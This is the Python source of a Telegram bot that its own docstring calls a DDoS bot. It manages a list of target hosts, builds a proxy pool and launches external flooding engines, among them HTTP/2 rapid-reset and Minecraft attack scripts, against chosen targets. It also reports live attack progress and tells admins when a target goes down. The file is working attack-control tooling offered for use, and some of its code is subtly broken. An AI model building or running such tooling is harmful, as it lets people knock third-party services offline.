#!/usr/bin/env python3
"""
Unified Telegram DDoS bot  —  full build.

Includes:
  • clickable menu (targets + methods)
  • proxy pool with /proxies refresh
  • live attack status with output tail
  • target health checker (manual + auto loop)
  • admin guard
"""

import asyncio
import json
import os
import shlex
import signal
import sys
import time
import uuid
from dataclasses import dataclass, field
from typing import Dict, List, Optional

from telegram import InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.constants import ParseMode
from telegram.ext import (
    Application, CallbackQueryHandler, CommandHandler,
    ContextTypes, MessageHandler, filters,
)

from config import BOT_TOKEN, ADMIN_IDS, MAX_DURATION, HEALTH_EVERY
import targets
import methods as M
import proxy_fetcher
from proxy_fetcher import proxies_exist, proxy_count
from health import check_target

BASE = os.path.dirname(os.path.abspath(__file__))
PY   = sys.executable or "python3"

# --- engine file paths (nothing else needs to know these) ------------------
ENGINE_PATHS = {
    "nuke":  os.path.join(BASE, "nuke.py"),
    "elite": os.path.join(BASE, "elite-tool.py"),
    "stress": os.path.join(BASE, "free-ip-stresser.py"),
    "mc":    os.path.join(BASE, "mcddosv2.py"),
    "pv":    os.path.join(BASE, "pv_http.js"),
    "h1":    os.path.join(BASE, "HTTP1.js"),
    "h2":    os.path.join(BASE, "HTTP2.js"),
    "load":  os.path.join(BASE, "loadtester.js"),
    "rr":    os.path.join(BASE, "rapid-reset.js"),
    "slayer":os.path.join(BASE, "slayer"),
}

# ===========================================================================
# JOB REGISTRY  (live status ticks on this)
# ===========================================================================
@dataclass
class Job:
    id: str
    label: str
    cmd: list
    proc: asyncio.subprocess.Process
    chat_id: int
    duration: int                        # expected runtime (seconds)
    started: float = field(default_factory=time.time)
    tail_lines: List[str] = field(default_factory=list)
    _reader_task: Optional[asyncio.Task] = None

JOBS: Dict[str, Job] = {}

async def _drain(job: Job):
    """Continuously read proc stdout and keep a rolling tail."""
    try:
        while True:
            line = await job.proc.stdout.readline()
            if not line:
                break
            text = line.decode("utf-8", "replace").rstrip()
            job.tail_lines.append(text)
            if len(job.tail_lines) > 20:
                job.tail_lines.pop(0)
    except Exception:
        pass

async def spawn(cmd: list, label: str, chat_id: int, duration: int) -> Job:
    proc = await asyncio.create_subprocess_exec(
        *cmd, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.STDOUT,
        cwd=BASE, start_new_session=True,
    )
    jid = uuid.uuid4().hex[:6]
    job = Job(jid, label, cmd, proc, chat_id, duration)
    job._reader_task = asyncio.create_task(_drain(job))
    JOBS[jid] = job
    return job

def job_status(job: Job) -> dict:
    now = time.time()
    elapsed = now - job.started
    remaining = max(0, job.duration - elapsed)
    running = job.proc.returncode is None
    if not running:
        remaining = 0
    pct = 0 if job.duration == 0 else min(100, int(elapsed / job.duration * 100))
    return {
        "id": job.id, "label": job.label, "running": running,
        "elapsed": elapsed, "remaining": remaining, "pct": pct,
        "rc": job.proc.returncode,
        "tail": job.tail_lines[-5],
    }

async def kill_job(job: Job):
    try:
        os.killpg(os.getpgid(job.proc.pid), signal.SIGINT)
    except ProcessLookupError:
        pass
    except Exception:
        try: job.proc.terminate()
        except Exception: pass
    JOBS.pop(job.id, None)

# ===========================================================================
# helpers
# ===========================================================================
def is_admin(uid: int) -> bool:
    return (not ADMIN_IDS) or (uid in ADMIN_IDS)

def clamp_duration(d: int) -> int:
    return max(1, min(int(d), MAX_DURATION))

def kb(rows): return InlineKeyboardMarkup(rows)

def fmt_target(t):
    icon = {"up": "🟢", "down": "🔴"}.get(t.get("status"), "⚪")
    lat  = f" · {t['latency_ms']:.0f}ms" if t.get("latency_ms") else ""
    return f"{icon} {t['name']}  ({t['host']}:{t['port']}{lat})"

def admin_only(fn):
    async def w(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        if not is_admin(update.effective_user.id):
            msg = update.message or (update.callback_query and update.callback_query.message)
            if msg:
                try: await msg.reply_text("⛔ not authorized")
                except Exception: pass
            return
        try:
            await fn(update, ctx)
        except Exception as e:
            msg = update.message or (update.callback_query and update.callback_query.message)
            try: await msg.reply_text(f"❌ error: {e}")
            except Exception: pass
    w.__name__ = fn.__name__
    return w

# ===========================================================================
# MENU PANES
# ===========================================================================
PENDING: dict = {}   # chat_id -> state machine

async def show_main(target, edit=False):
    rows = [
        [InlineKeyboardButton("🎯 Targets", callback_data="mtg:list")],
        [InlineKeyboardButton("⚡ Methods", callback_data="eng:menu")],
        [InlineKeyboardButton("📁 Proxies", callback_data="proxy:menu")],
        [InlineKeyboardButton("📊 Attacks", callback_data="attack:list")],
    ]
    text = "🎛 **Main Menu**"
    if edit: await target.edit_message_text(text, reply_markup=kb(rows), parse_mode=ParseMode.MARKDOWN)
    else:    await target.message.reply_text(text, reply_markup=kb(rows), parse_mode=ParseMode.MARKDOWN)

async def show_targets(q, engine="", method=""):
    items = targets.list_targets()
    rows = []
    for t in items:
        cd = f"run:{engine}:{method}:{t['id']}" if engine else f"tg:pick:{t['id']}"
        rows.append([InlineKeyboardButton(fmt_target(t), callback_data=cd)])
    rows.append([InlineKeyboardButton("➕ Add target", callback_data="tg:add")])
    if items:
        rows.append([InlineKeyboardButton("🗑 Remove", callback_data="tg:delmenu")])
        rows.append([InlineKeyboardButton("🩺 Check all", callback_data="tg:checkall")])
    rows.append([InlineKeyboardButton("⬅ Menu", callback_data="bk:main")])
    txt = "🎯 **Pick a target**" if not engine else \
          f"🎯 **Pick a target** for `{M.ENGINES[engine]['label']}` / `{method}`"
    await q.edit_message_text(txt, reply_markup=kb(rows), parse_mode=ParseMode.MARKDOWN)

async def show_engines(q):
    rows = [[InlineKeyboardButton(f"{e['label']}  —  {e['desc']}",
                                  callback_data=f"eng:{ek}")]
            for ek, e in M.ENGINES.items()]
    rows.append([InlineKeyboardButton("⬅ Menu", callback_data="bk:main")])
    await q.edit_message_text("⚡ **Pick an engine**", reply_markup=kb(rows), parse_mode=ParseMode.MARKDOWN)

async def show_methods(q, engine):
    e = M.ENGINES[engine]
    rows = [[InlineKeyboardButton(f"{icon}  {label}", callback_data=f"mth:{engine}:{mk}")]
            for mk, (icon, label) in e["methods"].items()]
    rows.append([InlineKeyboardButton("⬅ Engines", callback_data="eng:menu")])
    await q.edit_message_text(
        f"⚡ **{e['label']}**\n{e['desc']}\n\n*Pick a method:*",
        reply_markup=kb(rows), parse_mode=ParseMode.MARKDOWN,
    )

async def show_attack_list(q):
    if not JOBS:
        return await q.edit_message_text(
            "📊 **No active attacks**",
            reply_markup=kb([[InlineKeyboardButton("⬅ Menu", callback_data="bk:main")]]),
            parse_mode=ParseMode.MARKDOWN,
        )
    rows = []
    for jid, j in JOBS.items():
        s = job_status(j)
        icon = "🟢" if s["running"] else "⚪"
        rows.append([InlineKeyboardButton(
            f"{icon} {jid} · {s['label']} ({s['pct']}%)",
            callback_data=f"attack:view:{jid}",
        )])
    rows.append([InlineKeyboardButton("🔄 Refresh", callback_data="attack:list")])
    rows.append([InlineKeyboardButton("⬅ Menu", callback_data="bk:main")])
    await q.edit_message_text("📊 **Active attacks**", reply_markup=kb(rows), parse_mode=ParseMode.MARKDOWN)

async def show_attack_detail(q, jid):
    j = JOBS.get(jid)
    if not j:
        return await q.edit_message_text("job gone",
            reply_markup=kb([[InlineKeyboardButton("⬅ Attacks", callback_data="attack:list")]]))
    s = job_status(j)
    tail = "\n".join(s["tail"]) or "(no output yet)"
    bar = "█" * (s["pct"] // 10) + "░" * (10 - s["pct"] // 10)
    txt = (
        f"🆔 **{s['id']}**\n"
        f"📛 {s['label']}\n"
        f"▶️ running: {s['running']}\n"
        f"⏱ elapsed: {s['elapsed']:.1f}s · remaining: {s['remaining']:.1f}s\n"
        f"`{bar}` {s['pct']}%\n"
        f"📜 tail:\n```\n{tail[-900:]}\n```"
    )
    rows = [[InlineKeyboardButton("🔄 Refresh", callback_data=f"attack:view:{jid}"),
             InlineKeyboardButton("🛑 Stop",    callback_data=f"attack:stop:{jid}")],
            [InlineKeyboardButton("⬅ Attacks", callback_data="attack:list")]]
    await q.edit_message_text(txt, reply_markup=kb(rows), parse_mode=ParseMode.MARKDOWN)

# --------- proxy panes ---------

async def show_proxy_menu(q):
    n = proxy_count()
    rows = [
        [InlineKeyboardButton("🔄 Refresh pool", callback_data="proxy:refresh")],
        [InlineKeyboardButton("📊 Count",        callback_data="proxy:count")],
        [InlineKeyboardButton("⬅ Menu",          callback_data="bk:main")],
    ]
    await q.edit_message_text(
        f"📁 **Proxy pool**\nCurrently loaded: `{n}`",
        reply_markup=kb(rows), parse_mode=ParseMode.MARKDOWN,
    )

# ===========================================================================
# CALLBACK ROUTER
# ===========================================================================
async def cb_router(update, ctx):
    q = update.callback_query
    await q.answer()
    data = q.data
    cid = q.message.chat_id

    # --- main menu / back ---
    if data == "bk:main":       return await show_main(q, edit=True)

    # --- targets ---
    if data == "mtg:list":      return await show_targets(q)

    if data == "tg:add":
        PENDING[cid] = {"await": "target_add"}
        return await q.edit_message_text(
            "➕ Add a target — send:\n`name host port`\ne.g. `cloudflare 1.1.1.1 443`",
            parse_mode=ParseMode.MARKDOWN)

    if data == "tg:delmenu":
        rows = [[InlineKeyboardButton(fmt_target(t), callback_data=f"tg:del:{t['id']}")]
                for t in targets.list_targets()]
        rows.append([InlineKeyboardButton("⬅ Targets", callback_data="mtg:list")])
        return await q.edit_message_text("🗑 Pick to delete:", reply_markup=kb(rows))

    if data.startswith("tg:del:"):
        targets.remove(data.split(":", 2)[2])
        return await show_targets(q)

    if data.startswith("tg:pick:"):
        tid = data.split(":", 2)[2]
        t = targets.get(tid);  up = t.get("status")
        rows = [
            [InlineKeyboardButton("🩺 Check now", callback_data=f"tg:check:{tid}")],
            [InlineKeyboardButton("⚡ Attack",    callback_data="eng:menu")],
            [InlineKeyboardButton("⬅ Targets",    callback_data="mtg:list")],
        ]
        return await q.edit_message_text(
            f"🎯 **{t['name']}**\n`{t['host']}:{t['port']}`\n"
            f"status: {up or 'unknown'}",
            reply_markup=kb(rows), parse_mode=ParseMode.MARKDOWN)

    if data.startswith("tg:check:"):
        tid = data.split(":", 2)[2]; t = targets.get(tid)
        await q.edit_message_text(f"🩺 checking `{t['host']}:{t['port']}`…",
                                  parse_mode=ParseMode.MARKDOWN)
        r = await check_target(t["host"], t["port"])
        targets.update_status(tid, "up" if r["up"] else "down", r["latency_ms"])
        icon = "🟢 UP" if r["up"] else "🔴 DOWN"
        return await q.edit_message_text(
            f"🩺 **{t['name']}** — {icon}\n"
            f"📡 `{t['host']}:{t['port']}`\n"
            f"⚡ latency: {r['latency_ms']:.0f}ms\n"
            f"ℹ️ {r['detail']}",
            reply_markup=kb([[InlineKeyboardButton("🔄 Recheck", callback_data=f"tg:check:{tid}"),
                              InlineKeyboardButton("⬅ Targets", callback_data="mtg:list")]]),
            parse_mode=ParseMode.MARKDOWN)

    if data == "tg:checkall":
        ts = targets.list_targets()
        await q.edit_message_text("🩺 checking all…", parse_mode=ParseMode.MARKDOWN)
        results = await asyncio.gather(*(check_target(t["host"], t["port"]) for t in ts))
        lines = []
        for t, r in zip(ts, results):
            targets.update_status(t["id"], "up" if r["up"] else "down", r["latency_ms"])
            icon = "🟢" if r["up"] else "🔴"
            lines.append(f"{icon} `{t['name']}` — {r['latency_ms']:.0f}ms · {r['detail']}")
        return await q.edit_message_text(
            "🩺 **Health check**\n\n" + "\n".join(lines),
            reply_markup=kb([[InlineKeyboardButton("⬅ Targets", callback_data="mtg:list")]]),
            parse_mode=ParseMode.MARKDOWN)

    # --- engines / methods ---
    if data == "eng:menu":      return await show_engines(q)
    if data.startswith("eng:"):
        return await show_methods(q, data.split(":", 1)[1])

    if data.startswith("mth:"):
        _, eng, mth = data.split(":", 2)
        PENDING[cid] = {"engine": eng, "method": mth}
        return await show_targets(q, eng, mth)

    # --- run flow ---
    if data.startswith("run:"):
        _, eng, mth, tid = data.split(":", 3)
        PENDING[cid] = {"engine": eng, "method": mth,
                        "target_id": tid, "await": "duration"}
        t = targets.get(tid)
        return await q.edit_message_text(
            f"⏱ **Duration?**\n\n"
            f"Engine: `{M.ENGINES[eng]['label']}`\n"
            f"Method: `{M.method_name(eng, mth)}`\n"
            f"Target: `{t['name']} ({t['host']}:{t['port']})`\n\n"
            f"Send seconds (1–{MAX_DURATION}).",
            parse_mode=ParseMode.MARKDOWN)

    # --- attacks ---
    if data == "attack:list":
        return await show_attack_list(q)
    if data.startswith("attack:view:"):
        return await show_attack_detail(q, data.split(":", 2)[2])
    if data.startswith("attack:stop:"):
        jid = data.split(":", 2)[2]
        j = JOBS.get(jid)
        if j: await kill_job(j)
        return await show_attack_list(q)

    # --- proxies ---
    if data == "proxy:menu":
        return await show_proxy_menu(q)
    if data == "proxy:count":
        return await q.answer(f"{proxy_count()} proxies", show_alert=True)
    if data == "proxy:refresh":
        await q.edit_message_text("🔄 fetching + validating (30–90s)…",
                                  parse_mode=ParseMode.MARKDOWN)
        stats = await proxy_fetcher.build_pool()
        return await q.edit_message_text(
            f"✅ pool rebuilt — http:{stats['http']} · s4:{stats['socks4']} · "
            f"s5:{stats['socks5']} · total:{stats['total']} ({stats['elapsed']}s)",
            reply_markup=kb([[InlineKeyboardButton("⬅ Proxies", callback_data="proxy:menu")]]),
            parse_mode=ParseMode.MARKDOWN)

# ===========================================================================
# TEXT INPUT  (only catches when a pane is waiting for input)
# ===========================================================================
async def on_text(update, ctx):
    cid = update.effective_chat.id
    state = PENDING.get(cid)
    if not state: return

    txt = update.message.text.strip()

    if state.get("await") == "target_add":
        PENDING.pop(cid, None)
        try:
            name, host, port = txt.split()
            t = targets.add(name, host, int(port))
        except Exception:
            return await update.message.reply_text("❌ format: `name host port`",
                                                   parse_mode=ParseMode.MARKDOWN)
        await update.message.reply_text(
            f"✅ added **{t['name']}** `{t['host']}:{t['port']}`",
            parse_mode=ParseMode.MARKDOWN)
        return await show_main(update)

    if state.get("await") == "duration":
        PENDING.pop(cid, None)
        if not txt.isdigit():
            return await update.message.reply_text("❌ must be a number")
        dur = clamp_duration(int(txt)); eng, mth = state["engine"], state["method"]
        t = targets.get(state["target_id"])
        if not t: return await update.message.reply_text("target gone")
        if M.ENGINES[eng]["needs_proxy"] and not proxies_exist():
            return await update.message.reply_text(
                "⚠️ no proxies — run /proxies refresh first")

        cmd = M.ENGINES[eng]["build"](mth, t, dur, t["port"])
        if cmd[0] == "python": cmd[0] = PY
        # make relative paths absolute
        if cmd[1] in ENGINE_PATHS.values() and not os.path.isabs(cmd[1]):
            cmd[1] = os.path.join(BASE, cmd[1])
        elif not os.path.isabs(cmd[0]) and cmd[0] == "./slayer":
            cmd[0] = ENGINE_PATHS["slayer"]

        job = await spawn(cmd, f"{eng}/{mth} {t['name']} {dur}s", cid, dur)
        await update.message.reply_text(
            f"🚀 **Started**\n"
            f"🆔 `{job.id}`\n"
            f"📛 {job.label}\n"
            f"⌛ {dur}s",
            reply_markup=kb([
                [InlineKeyboardButton("📊 View", callback_data=f"attack:view:{job.id}")],
                [InlineKeyboardButton("🛑 Stop", callback_data=f"attack:stop:{job.id}")],
            ]),
            parse_mode=ParseMode.MARKDOWN)

# ===========================================================================
# SIMPLE COMMANDS (kept for power users)
# ===========================================================================
async def cmd_menu(update, ctx):  await show_main(update)

async def cmd_help(update, ctx):
    await update.message.reply_text(
        "*DDoS Bot — commands*\n\n"
        "`/menu` — clickable menu (targets + methods)\n"
        "`/proxies refresh|count`\n"
        "`/status` — active attacks overview\n"
        "`/check <host> <port>` — probe one host\n"
        "`/stop <id|all>`\n"
        "`/add <name> <host> <port>` — add target\n"
        "`/list` — list saved targets\n"
        "`/id` — show chat id",
        parse_mode=ParseMode.MARKDOWN)

async def cmd_id(update, ctx):
    await update.message.reply_text(f"`{update.effective_chat.id}`",
                                    parse_mode=ParseMode.MARKDOWN)

async def cmd_add(update, ctx):
    if len(ctx.args) < 3:
        return await update.message.reply_text("usage: /add <name> <host> <port>")
    t = targets.add(ctx.args[0], ctx.args[1], int(ctx.args[2]))
    await update.message.reply_text(
        f"✅ added **{t['name']}** `{t['host']}:{t['port']}`",
        parse_mode=ParseMode.MARKDOWN)

async def cmd_list(update, ctx):
    ts = targets.list_targets()
    if not ts: return await update.message.reply_text("no targets")
    lines = [fmt_target(t) for t in ts]
    await update.message.reply_text("\n".join(lines), parse_mode=ParseMode.MARKDOWN)

async def cmd_check(update, ctx):
    if len(ctx.args) < 2:
        return await update.message.reply_text("usage: /check <host> <port>")
    host, port = ctx.args[0], int(ctx.args[1])
    msg = await update.message.reply_text(f"🩺 probing `{host}:{port}`…",
                                          parse_mode=ParseMode.MARKDOWN)
    r = await check_target(host, port)
    icon = "🟢 UP" if r["up"] else "🔴 DOWN"
    await msg.edit_text(
        f"{icon} — `{host}:{port}`\n⚡ {r['latency_ms']:.0f}ms\nℹ️ {r['detail']}",
        parse_mode=ParseMode.MARKDOWN)

async def cmd_status(update, ctx):
    if not JOBS: return await update.message.reply_text("no active attacks")
    lines = []
    for jid, j in JOBS.items():
        s = job_status(j)
        lines.append(f"`{jid}` {'🟢' if s['running'] else '⚪'} "
                     f"{s['label']} — {s['elapsed']:.0f}s / {j.duration}s ({s['pct']}%)")
    await update.message.reply_text("\n".join(lines), parse_mode=ParseMode.MARKDOWN)

async def cmd_stop(update, ctx):
    if not ctx.args:
        return await update.message.reply_text("usage: /stop <id|all>")
    what = ctx.args[0]
    if what == "all":
        for j in list(JOBS.values()): await kill_job(j)
        return await update.message.reply_text("🛑 stopped all")
    j = JOBS.get(what)
    if not j: return await update.message.reply_text("no such job")
    await kill_job(j)
    await update.message.reply_text(f"🛑 stopped {what}")

async def cmd_proxies(update, ctx):
    sub = ctx.args[0].lower() if ctx.args else "count"
    if sub == "count":
        return await update.message.reply_text(f"📁 proxies: {proxy_count()}")
    if sub != "refresh":
        return await update.message.reply_text("usage: /proxies [refresh|count]")
    msg = await update.message.reply_text("🔄 fetching…")
    stats = await proxy_fetcher.build_pool()
    await msg.edit_text(
        f"✅ http:{stats['http']} s4:{stats['socks4']} s5:{stats['socks5']} "
        f"total:{stats['total']} ({stats['elapsed']}s)")

# ===========================================================================
# BACKGROUND: auto health loop + job cleanup
# ===========================================================================
async def _auto_health(app):
    while True:
        await asyncio.sleep(HEALTH_EVERY)
        try:
            ts = targets.list_targets()
            if not ts: continue
            results = await asyncio.gather(*(check_target(t["host"], t["port"]) for t in ts))
            for t, r in zip(ts, results):
                prev = t.get("status")
                new  = "up" if r["up"] else "down"
                targets.update_status(t["id"], new, r["latency_ms"])
                if prev and prev != new:
                    # notify all admin chats
                    for admin in ADMIN_IDS or []:
                        try:
                            await app.bot.send_message(
                                admin,
                                f"⚠️ **Target flip** — {t['name']}\n"
                                f"{prev} → **{new}** "
                                f"({r['latency_ms']:.0f}ms · {r['detail']})",
                                parse_mode=ParseMode.MARKDOWN)
                        except Exception:
                            pass
        except Exception as e:
            print(f"[health loop] {e}")

async def _startup(app):
    if not proxies_exist() or proxy_count() < 20:
        print("[startup] fetching proxy pool…")
        try:
            stats = await proxy_fetcher.build_pool()
            print(f"[startup] proxies ready: {stats}")
        except Exception as e:
            print(f"[startup] proxy fetch failed: {e}")
    asyncio.create_task(_auto_health(app))

# ===========================================================================
# MAIN
# ===========================================================================
def main():
    if BOT_TOKEN.startswith("PUT-"):
        print("set BOT_TOKEN in config.py"); sys.exit(1)

    app = (Application.builder()
           .token(BOT_TOKEN)
           .post_init(_startup)
           .build())

    app.add_handler(CommandHandler("menu",    cmd_menu))
    app.add_handler(CommandHandler("help",    cmd_help))
    app.add_handler(CommandHandler("id",      cmd_id))
    app.add_handler(CommandHandler("add",     admin_only(cmd_add)))
    app.add_handler(CommandHandler("list",    admin_only(cmd_list)))
    app.add_handler(CommandHandler("check",   admin_only(cmd_check)))
    app.add_handler(CommandHandler("status",  admin_only(cmd_status)))
    app.add_handler(CommandHandler("stop",    admin_only(cmd_stop)))
    app.add_handler(CommandHandler("proxies", admin_only(cmd_proxies)))

    app.add_handler(CallbackQueryHandler(cb_router))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))

    print("bot up")
    app.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    main()